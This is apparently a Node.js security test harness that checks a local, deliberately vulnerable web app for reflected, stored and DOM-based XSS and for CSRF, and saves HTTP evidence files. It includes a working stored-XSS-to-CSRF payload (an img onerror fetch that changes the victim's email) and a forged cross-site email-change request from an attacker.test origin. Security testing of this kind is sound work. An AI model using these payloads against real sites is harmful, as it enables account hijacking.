const fs = require('fs');
const path = require('path');

const BASE_URL = process.env.BASE_URL || 'http://127.0.0.1:3099';
const ROOT = path.resolve(__dirname, '..');

function saveEvidence(relPath, content) {
  const full = path.join(ROOT, relPath);
  fs.mkdirSync(path.dirname(full), { recursive: true });
  fs.writeFileSync(full, content, 'utf8');
}

async function run() {
  const summary = [];

  // 1. Login as synthetic user alice
  const loginRes = await fetch(`${BASE_URL}/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: 'username=alice&password=alice123',
    redirect: 'manual'
  });
  const setCookie = loginRes.headers.get('set-cookie') || '';
  const cookiePair = setCookie.split(';')[0];

  // 2. Reflected XSS (XSS-REF-01..05)
  const reflected = JSON.parse(fs.readFileSync(path.join(__dirname, 'xss/reflected-xss.json'), 'utf8'));
  for (const tc of reflected) {
    const url = `${BASE_URL}/search?q=${encodeURIComponent(tc.payload)}`;
    const res = await fetch(url);
    const body = await res.text();
    const rawReflected = body.includes(tc.payload);
    saveEvidence(
      `evidence/vulnerable/reflected-xss/${tc.id}_http.txt`,
      `TEST ID: ${tc.id}\nREQUEST: GET ${url}\nSTATUS: ${res.status}\nRAW_REFLECTED: ${rawReflected}\n\n--- RESPONSE SNIPPET ---\n${body.slice(0, 1200)}\n`
    );
    summary.push({ id: tc.id, pass: rawReflected, note: rawReflected ? 'Unescaped payload reflected' : 'Not reflected' });
  }

  // 3. Stored XSS (XSS-STR-01..05)
  const stored = JSON.parse(fs.readFileSync(path.join(__dirname, 'xss/stored-xss.json'), 'utf8'));
  for (const tc of stored) {
    await fetch(`${BASE_URL}/comments`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded',
        Cookie: cookiePair
      },
      body: `text=${encodeURIComponent(tc.payload)}`
    });
    const getRes = await fetch(`${BASE_URL}/comments`);
    const body = await getRes.text();
    const rawStored = body.includes(tc.payload);
    saveEvidence(
      `evidence/vulnerable/stored-xss/${tc.id}_http.txt`,
      `TEST ID: ${tc.id}\nREQUEST: POST ${BASE_URL}/comments\nPAYLOAD: ${tc.payload}\nREVISIT: GET ${BASE_URL}/comments -> ${getRes.status}\nRAW_STORED: ${rawStored}\n\n--- RESPONSE SNIPPET ---\n${body.slice(0, 1400)}\n`
    );
    summary.push({ id: tc.id, pass: rawStored, note: rawStored ? 'Unescaped payload stored & rendered' : 'Not stored raw' });
  }

  // 4. DOM-based XSS (XSS-DOM-01..05)
  const dom = JSON.parse(fs.readFileSync(path.join(__dirname, 'xss/dom-xss.json'), 'utf8'));
  const domJsRes = await fetch(`${BASE_URL}/dom-banner.js`);
  const domJs = await domJsRes.text();
  const hasInnerHtmlSink = domJs.includes('.innerHTML');
  for (const tc of dom) {
    const testUrl = tc.target.includes('#')
      ? `${BASE_URL}/#${encodeURIComponent(tc.payload)}`
      : `${BASE_URL}/?msg=${encodeURIComponent(tc.payload)}`;
    saveEvidence(
      `evidence/vulnerable/dom-xss/${tc.id}_trace.txt`,
      `TEST ID: ${tc.id}\nTEST_URL: ${testUrl}\nSINK_FILE: /dom-banner.js\nINNER_HTML_SINK_PRESENT: ${hasInnerHtmlSink}\nPAYLOAD: ${tc.payload}\n`
    );
    summary.push({ id: tc.id, pass: hasInnerHtmlSink, note: 'innerHTML sink confirmed in dom-banner.js' });
  }

  // 5. CSRF-01 (Cross-site POST /change-email without CSRF token)
  const csrfRes = await fetch(`${BASE_URL}/change-email`, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/x-www-form-urlencoded',
      Origin: 'http://attacker.test:4000',
      Referer: 'http://attacker.test:4000/',
      Cookie: cookiePair
    },
    body: 'email=pwned-by-csrf@attacker.test'
  });
  const csrfBody = await csrfRes.text();
  const csrfSucceeded = csrfRes.status === 200 && csrfBody.includes('pwned-by-csrf@attacker.test');
  saveEvidence(
    'evidence/vulnerable/csrf/CSRF-01_http.txt',
    `TEST ID: CSRF-01\nREQUEST: POST ${BASE_URL}/change-email\nORIGIN: http://attacker.test:4000\nSET-COOKIE_OBSERVED: ${setCookie}\nSTATUS: ${csrfRes.status}\nEMAIL_CHANGED: ${csrfSucceeded}\n`
  );
  summary.push({ id: 'CSRF-01', pass: csrfSucceeded, note: csrfSucceeded ? 'Cross-site email change succeeded' : 'Blocked' });

  // 6. CHAIN-01 (Stored-XSS-to-CSRF)
  const chainPayload = `<img src=x onerror="fetch('/change-email',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'email=chained@attacker.test'})">`;
  await fetch(`${BASE_URL}/comments`, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/x-www-form-urlencoded',
      Cookie: cookiePair
    },
    body: `text=${encodeURIComponent(chainPayload)}`
  });
  const chainGet = await fetch(`${BASE_URL}/comments`);
  const chainBody = await chainGet.text();
  const chainStored = chainBody.includes(chainPayload);
  saveEvidence(
    'evidence/vulnerable/csrf/CHAIN-01_http.txt',
    `TEST ID: CHAIN-01\nPAYLOAD: ${chainPayload}\nSTORED_UNESCAPED: ${chainStored}\n`
  );
  summary.push({ id: 'CHAIN-01', pass: chainStored, note: chainStored ? 'Stored-XSS-to-CSRF payload rendered unescaped' : 'Blocked' });

  console.log(JSON.stringify(summary, null, 2));
}

run().catch((err) => {
  console.error(err);
  process.exit(1);
});
